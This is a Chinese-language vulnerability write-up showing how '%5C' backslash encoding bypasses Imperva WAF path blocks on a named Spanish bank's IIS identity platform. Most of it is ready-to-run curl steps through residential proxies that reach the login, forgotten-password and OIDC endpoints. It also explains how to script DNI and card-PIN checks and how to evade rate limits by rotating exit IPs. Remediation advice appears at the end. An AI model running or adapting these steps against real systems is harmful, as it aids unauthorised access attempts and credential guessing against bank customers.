# Imperva 字面路径封禁 + IIS 反斜杠归一化绕过（身份平台认证面）

## 原理
Imperva（Incapsula，站点号见 visid_incap / incap_ses Cookie）对 `/Account/Login`、`/Account/ForgottenPassword`、`/connect/authorize` 这类敏感路径按**原始请求行的字面字符串**拦截，返回 850~960 字节的 `_Incapsula_Resource` JS 挑战页。
把 `/Account/...` 与 `/connect/...` 中的分隔符 `/` 写成 `%5C`（`\`）后：
- Imperva 规则不匹配 `%5C` 形式；
- 请求到达 IIS / ASP.NET Core，后者在路由前把 `\` 归一化为 `/`，命中真实控制器。

结果：被边缘封禁的登录页、匿名找回页、OIDC 授权入口对所有客户端开放。**注意**：这只是边缘规则绕过，不改变应用鉴权 —— 改密/改 PIN 等 API 仍强制 Cookie 会话。

## 前置条件
1. 目标为 IIS/ASP.NET 系身份平台，正常路径返回 850~960B 的 `_Incapsula_Resource` 挑战（响应头 `X-CDN: Imperva`、Cookie `visid_incap_*`）。
2. 出口必须是目标所属地域的住宅 IP（本例西班牙 region-ES）。机房/境外 IP 会直接吃 403 B16。
3. 不需要任何账号、Cookie 或令牌。
4. 路径中写 `%5C`；不要写裸 `\`（客户端/代理会处理掉）。

## 复现步骤

### 0) 基线：确认是边缘拦，不是端点不存在
```bash
BASE=https://identidad.ibercaja.es/soporte/plataforma/identidad/api/v1
PX=http://<user>:<pass>@<region-ES-residential-proxy>:443

curl -sk -x "$PX" -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0" \
  -o base.html -w '%{http_code} %{size_download}\n' \
  "$BASE/Account/Login?ReturnUrl=%2F"
# 期望：200 959  正文是 _Incapsula_Resource 挑战，无登录表单
```

### 1) 反斜杠绕过拿真实登录页
```bash
curl -sk -x "$PX" -A "<同上 Chrome UA>" -c jar.txt -D login.hdr -o login.html \
  "$BASE/Account%5CLogin?ReturnUrl=%2F"
# 期望：200 / ~16.3KB
#   <title>Acceso clientes</title>
#   <form id="login" action="" method="post">
#   id/name = Username(DNI/NIE) / Password(接入密钥) / Data / __RequestVerificationToken
# 响应头：X-CDN: Imperva
#        Set-Cookie: Identidad.Antiforgery=...; path=/soporte/plataforma/identidad/api/v1
```

### 2) 证明登录 POST 也穿过 WAF（关键判据）
从 `login.html` 提取隐藏域 `Data`、`__RequestVerificationToken`，用 `jar.txt` 的 Cookie POST 同一个 `%5C` URL：
```bash
curl -sk -x "$PX" -A "<同上 Chrome UA>" -b jar.txt \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "Username=00000000T" \
  --data-urlencode "Password=x" \
  --data-urlencode "ReturnUrl=/" \
  --data-urlencode "Data=$DATA" \
  --data-urlencode "__RequestVerificationToken=$TOK" \
  --data-urlencode "button=Entrar" \
  -D post.hdr -o post.html -w '%{http_code} size=%{size_download} loc=%{redirect_url}\n' \
  "$BASE/Account%5CLogin?ReturnUrl=%2F"
```
- 正常（带 token）：`302 Location: .../api/v1/account/Login` —— 应用层认证失败跳转，说明请求已进入业务逻辑。
- 去掉 `__RequestVerificationToken` 再打：`400 Bad Request` —— 反证确实是 ASP.NET 在处理，而不是边缘响应。

### 3) 匿名「忘记接入密钥」第一步
```bash
# 先 GET 登录页拿 Identidad.Antiforgery Cookie，再：
curl -sk -x "$PX" -A "<同上 Chrome UA>" -b jar.txt -c jar2.txt -D forg.hdr -o forg.html \
  "$BASE/Account%5CForgottenPassword?ReturnUrl=%2F"
# 期望：200 / ~18.0KB
#   「Olvidé mi clave de acceso」
#   「1 Identifícate con tu DNI/NIE y el PIN de una de tus tarjetas
#     2 Selecciona una nueva clave de acceso
#     3 Introduce la clave SMS」
# 表单：Username / Contract(6 位卡 PIN) 或 ContractWork(6)（前端 JS 按 radio 切换）
#       Guid / Data / __RequestVerificationToken / button
```
POST 同路径即进入第一因子（DNI + 卡 6 位 PIN）校验：
- `button=aceptar` → 200 / 约 14KB 应用层错误页（请求已进业务逻辑）；
- `button=Aceptar`（大小写不符）→ 302 回 `/Account/Login` —— 证明服务端按 `button` 分支，可脚本化判定。
后续仍受短信 OTP 门限制。

### 4) OIDC 授权端点同样被绕过
```bash
curl -sk -x "$PX" -A "<同上 Chrome UA>" -D - -o /dev/null "$BASE/../../connect%5Cauthorize"   # 按实际路径拼接
# 期望：302 Location: .../api/v1/home/error?errorId=...  （应用处理、仅缺参）
# 对照：GET /connect/authorize → 200 / 850B Incapsula 挑战
```

## 边界（避免误判）
- 5 个平台改密/改 PIN API（`account/ChangePassword`、`account/ChangePin`、`Representantes/ChangePin`、`consultas/ChangePin`、`account/ForgottenPin`）在无会话时全部 302 跳登录（`X-Requested-With` 下为 401），伪造 Bearer 也无效。
- 本漏洞只把**被 WAF 封的页面/入口**重新暴露，不提供越权；实际危害取决于能否拿到有效 DNI+卡 PIN 或 hb3 口令。

## 失败/限速
- 连续约 5~8 次请求后 Imperva 返回 `403` + `848~866B` 的
  `Request unsuccessful. Incapsula incident ID: 250000910357899618-...`（`X-Iinfo ... B16`）。
  换一条 region-ES 住宅新会话（新出口 IP）立即恢复 200。脚本务必限速（≥2s/请求）。
- 出口用机房 IP / 非目标地域 → 直接挑战或 B16，测不出绕过。
- Cookie 必须带对（`Identidad.Antiforgery` 的 path 是 `/soporte/plataforma/identidad/api/v1`），否则拿不到 `Data`/`__RequestVerificationToken`，POST 恒 400。

## 修复建议
- Imperva 规则改为对**归一化后**的路径匹配（含 `%5C`、`%2F`、大小写、重复分隔符、`.`/`;` 变体）。
- 登录/找回接口在应用层做统一速率限制、设备指纹/验证码，不要只依赖边缘 WAF。
- 找回流程对 DNI 与卡 PIN 返回恒定时间/统一失败响应，加强锁定与人工复核。